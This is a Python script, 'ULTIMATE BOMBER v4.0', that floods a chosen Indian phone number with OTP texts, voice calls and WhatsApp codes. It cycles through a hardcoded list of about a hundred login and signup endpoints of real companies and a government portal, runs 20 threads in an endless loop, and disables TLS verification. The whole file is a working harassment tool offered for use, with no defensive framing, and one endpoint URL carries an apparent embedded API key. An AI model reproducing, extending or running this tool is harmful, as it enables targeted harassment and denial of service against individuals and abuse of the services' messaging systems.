import requests
import random
import time
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
import os
import json
import warnings
from urllib3.exceptions import InsecureRequestWarning

# Suppress SSL warnings
warnings.filterwarnings('ignore', category=InsecureRequestWarning)
requests.packages.urllib3.disable_warnings(requests.packages.urllib3.exceptions.InsecureRequestWarning)

class ProBomber:
    def __init__(self):
        self.services = self.load_services()
        self.is_running = False
        self.stats = {
            'total_requests': 0,
            'successful': 0,
            'failed': 0,
            'cycles': 0,
            'start_time': time.time()
        }
        
    def load_services(self):
        return [
            {
                "name": "Tata Capital Voice Call",
                "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","isOtpViaCallAtLogin":"true"}}'
            }, {
                "name": "1MG Voice Call",
                "url": "https://www.1mg.com/auth_api/v6/create_token",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=utf-8"},
                "data": lambda phone: f'{{"number":"{phone}","otp_on_call":true}}'
            }, {
                "name": "Swiggy Call Verification",
                "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=utf-8"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Myntra Voice Call",
                "url": "https://www.myntra.com/gw/mobile-auth/voice-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Flipkart Voice Call",
                "url": "https://www.flipkart.com/api/6/user/voice-otp/generate",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Amazon Voice Call",
                "url": "https://www.amazon.in/ap/signin",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"phone={phone}&action=voice_otp"
            }, {
                "name": "Paytm Voice Call",
                "url": "https://accounts.paytm.com/signin/voice-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Zomato Voice Call",
                "url": "https://www.zomato.com/php/o2_api_handler.php",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"phone={phone}&type=voice"
            }, {
                "name": "MakeMyTrip Voice Call",
                "url": "https://www.makemytrip.com/api/4/voice-otp/generate",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Goibibo Voice Call",
                "url": "https://www.goibibo.com/user/voice-otp/generate/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Ola Voice Call",
                "url": "https://api.olacabs.com/v1/voice-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Uber Voice Call",
                "url": "https://auth.uber.com/v2/voice-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "KPN WhatsApp",
                "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6",
                "method": "POST",
                "headers": {
                    "x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f",
                    "content-type": "application/json; charset=UTF-8"
                },
                "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}'
            }, {
                "name": "Foxy WhatsApp",
                "url": "https://www.foxy.in/api/v2/users/send_otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}'
            }, {
                "name": "Stratzy WhatsApp",
                "url": "https://stratzy.in/api/web/whatsapp/sendOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phoneNo":"{phone}"}}'
            }, {
                "name": "Jockey WhatsApp",
                "url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "Rappi WhatsApp",
                "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=utf-8"},
                "data": lambda phone: f'{{"country_code":"+91","phone":"{phone}"}}'
            }, {
                "name": "Eka Care WhatsApp",
                "url": "https://auth.eka.care/auth/init",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=UTF-8"},
                "data": lambda phone: f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{phone}"}},"type":"mobile"}}'
            }, {
                "name": "Lenskart SMS",
                "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}'
            }, {
                "name": "NoBroker SMS",
                "url": "https://www.nobroker.in/api/v3/account/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"phone={phone}&countryCode=IN"
            }, {
                "name": "PharmEasy SMS",
                "url": "https://pharmeasy.in/api/v2/auth/send-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Wakefit SMS",
                "url": "https://api.wakefit.co/api/consumer-sms-otp/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Byju's SMS",
                "url": "https://api.byjus.com/v2/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Hungama OTP",
                "url": "https://communication.api.hungama.com/v1/communication/otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'
            }, {
                "name": "Meru Cab",
                "url": "https://merucabapp.com/api/otp/generate",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"mobile_number={phone}"
            }, {
                "name": "Doubtnut",
                "url": "https://api.doubtnut.com/v4/student/login",
                "method": "POST",
                "headers": {"content-type": "application/json; charset=utf-8"},
                "data": lambda phone: f'{{"phone_number":"{phone}","language":"en"}}'
            }, {
                "name": "PenPencil",
                "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
                "method": "POST",
                "headers": {"content-type": "application/json; charset=utf-8"},
                "data": lambda phone: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{phone}"}}'
            }, {
                "name": "Snitch",
                "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile_number":"+91{phone}"}}'
            }, {
                "name": "Dayco India",
                "url": "https://ekyc.daycoindia.com/api/nscript_functions.php",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                "data": lambda phone: f"api=send_otp&brand=dayco&mob={phone}&resend_otp=resend_otp"
            }, {
                "name": "BeepKart",
                "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","city":362}}'
            }, {
                "name": "Lending Plate",
                "url": "https://lendingplate.com/api.php",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                "data": lambda phone: f"mobiles={phone}&resend=Resend"
            }, {
                "name": "ShipRocket",
                "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobileNumber":"{phone}"}}'
            }, {
                "name": "GoKwik",
                "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","country":"in"}}'
            }, {
                "name": "NewMe",
                "url": "https://prodapi.newme.asia/web/otp/request",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile_number":"{phone}","resend_otp_request":true}}'
            }, {
                "name": "Univest",
                "url": lambda phone: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "Smytten",
                "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","email":"test@example.com"}}'
            }, {
                "name": "CaratLane",
                "url": "https://www.caratlane.com/cg/dhevudu",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"query":"mutation {{SendOtp(input: {{mobile: \\"{phone}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}}) {{status {{message code}}}}}}"}}'
            }, {
                "name": "BikeFixup",
                "url": "https://api.bikefixup.com/api/v2/send-registration-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=UTF-8"},
                "data": lambda phone: f'{{"phone":"{phone}","app_signature":"4pFtQJwcz6y"}}'
            }, {
                "name": "WellAcademy",
                "url": "https://wellacademy.in/store/api/numberLoginV2",
                "method": "POST",
                "headers": {"Content-Type": "application/json; charset=UTF-8"},
                "data": lambda phone: f'{{"contact_no":"{phone}"}}'
            }, {
                "name": "ServeTel",
                "url": "https://api.servetel.in/v1/auth/otp",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=utf-8"},
                "data": lambda phone: f"mobile_number={phone}"
            }, {
                "name": "GoPink Cabs",
                "url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                "data": lambda phone: f"check_mobile_number=1&contact={phone}"
            }, {
                "name": "Shemaroome",
                "url": "https://www.shemaroome.com/users/resend_otp",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                "data": lambda phone: f"mobile_no=%2B91{phone}"
            }, {
                "name": "Cossouq",
                "url": "https://www.cossouq.com/mobilelogin/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"mobilenumber={phone}&otptype=register"
            }, {
                "name": "MyImagineStore",
                "url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                "data": lambda phone: f"mobile={phone}"
            }, {
                "name": "Otpless",
                "url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","selectedCountryCode":"+91"}}'
            }, {
                "name": "MyHubble Money",
                "url": "https://api.myhubble.money/v1/auth/otp/generate",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phoneNumber":"{phone}","channel":"SMS"}}'
            }, {
                "name": "Tata Capital Business",
                "url": "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobileNumber":"{phone}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}}'
            }, {
                "name": "DealShare",
                "url": "https://services.dealshare.in/userservice/api/v1/user-login/send-login-code",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","hashCode":"k387IsBaTmn"}}'
            }, {
                "name": "Snapmint",
                "url": "https://api.snapmint.com/v1/public/sign_up",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Housing.com",
                "url": "https://login.housing.com/api/v2/send-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","country_url_name":"in"}}'
            }, {
                "name": "RentoMojo",
                "url": "https://www.rentomojo.com/api/RMUsers/isNumberRegistered",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Khatabook",
                "url": "https://api.khatabook.com/v1/auth/request-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","app_signature":"wk+avHrHZf2"}}'
            }, {
                "name": "Netmeds",
                "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Nykaa",
                "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"source=sms&app_version=3.0.9&mobile_number={phone}&platform=ANDROID&domain=nykaa"
            }, {
                "name": "RummyCircle",
                "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","isPlaycircle":false}}'
            }, {
                "name": "Animall",
                "url": "https://animall.in/zap/auth/login",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","signupPlatform":"NATIVE_ANDROID"}}'
            }, {
                "name": "PenPencil V3",
                "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Entri",
                "url": "https://entri.app/api/v3/users/check-phone/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}"}}'
            }, {
                "name": "Cosmofeed",
                "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","version":"1.4.28"}}'
            }, {
                "name": "Aakash",
                "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile_number":"{phone}","activity_type":"aakash-myadmission"}}'
            }, {
                "name": "Revv",
                "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","deviceType":"website"}}'
            }, {
                "name": "DeHaat",
                "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","client_id":"kisan-app"}}'
            }, {
                "name": "A23 Games",
                "url": "https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","device_id":"android123","model":"Google,Android SDK built for x86,10"}}'
            }, {
                "name": "Spencer's",
                "url": "https://jiffy.spencers.in/user/auth/otp/send",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "PayMe India",
                "url": "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"phone":"{phone}","app_signature":"S10ePIIrbH3"}}'
            }, {
                "name": "Shopper's Stop",
                "url": "https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","type":"SIGNIN_WITH_MOBILE"}}'
            }, {
                "name": "Hyuga Auth",
                "url": "https://hyuga-auth-service.pratech.live/v1/auth/otp/generate",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "BigCash",
                "url": lambda phone: f"https://www.bigcash.live/sendsms.php?mobile={phone}&ip=192.168.1.1",
                "method": "GET",
                "headers": {"Referer": "https://www.bigcash.live/games/poker"},
                "data": None
            }, {
                "name": "Lifestyle Stores",
                "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"signInMobile":"{phone}","channel":"sms"}}'
            }, {
                "name": "WorkIndia",
                "url": lambda phone: f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={phone}&version_number=623",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "PokerBaazi",
                "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","mfa_channels":"phno"}}'
            }, {
                "name": "My11Circle",
                "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json;charset=UTF-8"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "MamaEarth",
                "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "HomeTriangle",
                "url": "https://hometriangle.com/api/partner/xauth/signup/otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Wellness Forever",
                "url": "https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer",
                "method": "POST",
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "data": lambda phone: f"method=firstRegisterApi&data={{\"customerMobile\":\"{phone}\",\"generateOtp\":\"true\"}}"
            }, {
                "name": "HealthMug",
                "url": "https://api.healthmug.com/account/createotp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Vyapar",
                "url": lambda phone: f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={phone}",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "Kredily",
                "url": "https://app.kredily.com/ws/v1/accounts/send-otp/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "Tata Motors",
                "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","sendOtp":"true"}}'
            }, {
                "name": "Moglix",
                "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","buildVersion":"24.0"}}'
            }, {
                "name": "MyGov",
                "url": lambda phone: f"https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={phone}&gender=male",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "TrulyMadly",
                "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","locale":"IN"}}'
            }, {
                "name": "Apna",
                "url": "https://production.apna.co/api/userprofile/v1/otp/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","hash_type":"play_store"}}'
            }, {
                "name": "CodFirm",
                "url": lambda phone: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{phone}&email=&storeUrl=bellavita1.myshopify.com",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "Swipe",
                "url": "https://app.getswipe.in/api/user/mobile_login",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","resend":true}}'
            }, {
                "name": "More Retail",
                "url": "https://omni-api.moreretail.in/api/v1/login/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","hash_key":"XfsoCeXADQA"}}'
            }, {
                "name": "Country Delight",
                "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","platform":"Android","mode":"new_user"}}'
            }, {
                "name": "AstroSage",
                "url": lambda phone: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={phone}",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "Rapido",
                "url": "https://customer.rapido.bike/api/otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }, {
                "name": "TooToo",
                "url": "https://tootoo.in/graphql",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"query":"query sendOtp($mobile_no: String!, $resend: Int!) {{ sendOtp(mobile_no: $mobile_no, resend: $resend) {{ success __typename }} }}","variables":{{"mobile_no":"{phone}","resend":0}}}}'
            }, {
                "name": "ConfirmTkt",
                "url": lambda phone: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={phone}",
                "method": "GET",
                "headers": {},
                "data": None
            }, {
                "name": "BetterHalf",
                "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","isd_code":"91"}}'
            }, {
                "name": "Charzer",
                "url": "https://api.charzer.com/auth-service/send-otp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}","appSource":"CHARZER_APP"}}'
            }, {
                "name": "Nuvama Wealth",
                "url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobileNo":"{phone}","emailID":"test@example.com"}}'
            }, {
                "name": "Mpokket",
                "url": "https://web-api.mpokket.in/registration/sendOtp",
                "method": "POST",
                "headers": {"Content-Type": "application/json"},
                "data": lambda phone: f'{{"mobile":"{phone}"}}'
            }
        ]
    
    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')
    
    def print_banner(self):
        banner = r"""
  ____  ____    _    _   _ 
 |  _ \| __ )  / \  | \ | |
 | |_) |  _ \ / _ \ |  \| |
 |  _ <| |_) / ___ \| |\  |
 |_| \_\____/_/   \_\_| \_|
                           
        ULTIMATE BOMBER v4.0
      Continuous Attack System
        """
        print(banner)
    
    def print_stats(self, phone):
        elapsed = time.time() - self.stats['start_time']
        rpm = (self.stats['total_requests'] / elapsed * 60) if elapsed > 0 else 0
        success_rate = (self.stats['successful'] / self.stats['total_requests'] * 100) if self.stats['total_requests'] > 0 else 0
        
        print("=" * 60)
        print("REAL-TIME STATISTICS")
        print("=" * 60)
        print(f"Target        : {phone}")
        print(f"Runtime       : {elapsed:.1f}s ({rpm:.1f} RPM)")
        print(f"Cycles        : {self.stats['cycles']}")
        print(f"Total Requests: {self.stats['total_requests']}")
        print(f"Successful    : {self.stats['successful']}")
        print(f"Failed        : {self.stats['failed']}")
        print(f"Success Rate  : {success_rate:.1f}%")
        print("=" * 60)
    
    def validate_phone(self, phone):
        return len(phone) == 10 and phone[0] in '6789' and phone.isdigit()
    
    def make_request(self, service, phone):
        try:
            if callable(service['url']):
                url = service['url'](phone)
            else:
                url = service['url']
            
            if callable(service['data']):
                data = service['data'](phone)
            else:
                data = service['data']
            
            if service['method'] == 'POST':
                if isinstance(data, dict):
                    response = requests.post(
                        url, 
                        json=data, 
                        headers=service['headers'], 
                        timeout=5,
                        verify=False
                    )
                else:
                    response = requests.post(
                        url, 
                        data=data, 
                        headers=service['headers'], 
                        timeout=5,
                        verify=False
                    )
            else:
                response = requests.get(
                    url, 
                    headers=service['headers'], 
                    timeout=5,
                    verify=False
                )
            
            success = response.status_code in [200, 201]
            return success, response.status_code
            
        except Exception:
            return False, 0
    
    def high_speed_attack(self, phone, requests_per_cycle=50, threads=20):
        if not self.validate_phone(phone):
            print(f"[ERROR] Invalid phone number: {phone}")
            return
        
        self.is_running = True
        self.stats = {'total_requests': 0, 'successful': 0, 'failed': 0, 'cycles': 0, 'start_time': time.time()}
        
        print(f"[START] High-speed attack initiated on: {phone}")
        print(f"[INFO] Mode: Continuous Auto-Restart")
        print(f"[INFO] Requests per cycle: {requests_per_cycle}")
        print(f"[INFO] Threads: {threads}")
        print(f"[INFO] Press CTRL+C to terminate")
        print("")
        time.sleep(2)
        
        try:
            while self.is_running:
                cycle_start = time.time()
                self.stats['cycles'] += 1
                
                with ThreadPoolExecutor(max_workers=threads) as executor:
                    futures = []
                    
                    for _ in range(requests_per_cycle):
                        if not self.is_running:
                            break
                        service = random.choice(self.services)
                        future = executor.submit(self.make_request, service, phone)
                        futures.append((service, future))
                    
                    for service, future in futures:
                        try:
                            success, status_code = future.result(timeout=6)
                            
                            self.stats['total_requests'] += 1
                            if success:
                                self.stats['successful'] += 1
                                status = "SUCCESS"
                            else:
                                self.stats['failed'] += 1
                                status = "FAILED"
                            
                            self.clear_screen()
                            self.print_banner()
                            self.print_stats(phone)
                            print(f"[{status}] {service['name']} - Code: {status_code}")
                            
                        except Exception:
                            self.stats['total_requests'] += 1
                            self.stats['failed'] += 1
                
                if self.is_running:
                    cycle_time = time.time() - cycle_start
                    self.clear_screen()
                    self.print_banner()
                    self.print_stats(phone)
                    
                    print("-" * 40)
                    print(f"Cycle {self.stats['cycles']} completed in {cycle_time:.2f}s")
                    cycle_rate = (requests_per_cycle / cycle_time) if cycle_time > 0 else 0
                    print(f"Cycle Speed: {cycle_rate:.1f} requests/second")
                    print("Preparing next cycle...")
                    print("-" * 40)
                    
                    restart_delay = random.uniform(0.5, 1.0)
                    time.sleep(restart_delay)
        
        except KeyboardInterrupt:
            self.stop_attack()
            print("\n[STOP] Attack terminated by user")
    
    def stop_attack(self):
        self.is_running = False
    
    def list_services(self):
        service_types = {}
        for service in self.services:
            service_type = "Voice" if "Voice" in service['name'] else "WhatsApp" if "WhatsApp" in service['name'] else "SMS"
            if service_type not in service_types:
                service_types[service_type] = []
            service_types[service_type].append(service['name'])
        return service_types

def main():
    bomber = ProBomber()
    
    if len(sys.argv) < 2:
        bomber.print_banner()
        print("""
USAGE:
  python bomber.py <phone> [requests_per_cycle] [threads]

EXAMPLES:
  python bomber.py 9876543210
  python bomber.py 9876543210 100
  python bomber.py 9876543210 80 25

COMMANDS:
  python bomber.py services   Show available services

PARAMETERS:
  phone             - 10-digit target number
  requests_per_cycle- Requests per cycle (default: 50)
  threads           - Concurrent threads (default: 20)

FEATURES:
  - High-speed multi-threaded attacks
  - Continuous auto-restart
  - Real-time statistics
  - No SSL warnings
        """)
        return
    
    if sys.argv[1] == "services":
        services = bomber.list_services()
        bomber.print_banner()
        print("\nAVAILABLE SERVICES:")
        print("-" * 50)
        total = 0
        for service_type, names in services.items():
            print(f"{service_type} Services ({len(names)}):")
            for name in names:
                print(f"  • {name}")
            total += len(names)
            print()
        print(f"Total Services: {total}")
        print("-" * 50)
        return
    
    phone = sys.argv[1]
    requests_per_cycle = int(sys.argv[2]) if len(sys.argv) > 2 else 50
    threads = int(sys.argv[3]) if len(sys.argv) > 3 else 20
    
    requests_per_cycle = min(requests_per_cycle, 200)
    threads = min(threads, 50)
    
    try:
        bomber.high_speed_attack(phone, requests_per_cycle, threads)
        
        elapsed = time.time() - bomber.stats['start_time']
        success_rate = (bomber.stats['successful'] / bomber.stats['total_requests'] * 100) if bomber.stats['total_requests'] > 0 else 0
        rpm = (bomber.stats['total_requests'] / elapsed * 60) if elapsed > 0 else 0
        
        print("\n" + "=" * 60)
        print("ATTACK SUMMARY REPORT")
        print("=" * 60)
        print(f"Target        : {phone}")
        print(f"Runtime       : {elapsed:.1f} seconds")
        print(f"Total Cycles  : {bomber.stats['cycles']}")
        print(f"Total Requests: {bomber.stats['total_requests']}")
        print(f"Successful    : {bomber.stats['successful']}")
        print(f"Failed        : {bomber.stats['failed']}")
        print(f"Success Rate  : {success_rate:.1f}%")
        print(f"Speed         : {rpm:.1f} requests/minute")
        print("=" * 60)
        
    except Exception as e:
        print(f"[ERROR] {e}")

if __name__ == "__main__":
    main()